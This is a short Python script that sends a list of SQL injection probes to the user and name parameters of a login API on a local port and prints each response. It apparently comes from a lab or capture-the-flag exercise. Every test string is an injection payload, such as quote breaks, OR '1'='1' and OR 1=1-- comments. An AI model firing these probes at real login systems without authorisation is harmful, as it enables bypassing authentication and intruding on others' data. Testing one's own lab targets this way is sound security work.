import urllib.request
import urllib.parse

base = "http://127.0.0.1:26785"

# Test 1: basic probes on login - name param
tests = [
    ("user=test&name=test'", "basic quote on name"),
    ("user=test'&name=test", "basic quote on user"),
    ("user=test&name=test'+OR+'1'='1", "OR true on name"),
    ("user=test'+OR+'1'='1&name=test", "OR true on user"),
    ("user=test&name=test'+AND+'1'='1", "AND true on name"),
    ("user=test'+AND+'1'='1&name=test", "AND true on user"),
    ("user=test&name=test'+AND+'1'='2", "AND false on name"),
    ("user=test'+AND+'1'='2&name=test", "AND false on user"),
    ("user=test&name='+OR+1=1--", "OR 1=1 comment on name"),
    ("user='+OR+1=1--&name=test", "OR 1=1 comment on user"),
]

for params, desc in tests:
    url = f"{base}/api/login?{params}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc}] ({len(body)} bytes): {body[:100]}")
    except Exception as e:
        print(f"[{desc}] ERROR: {e}")

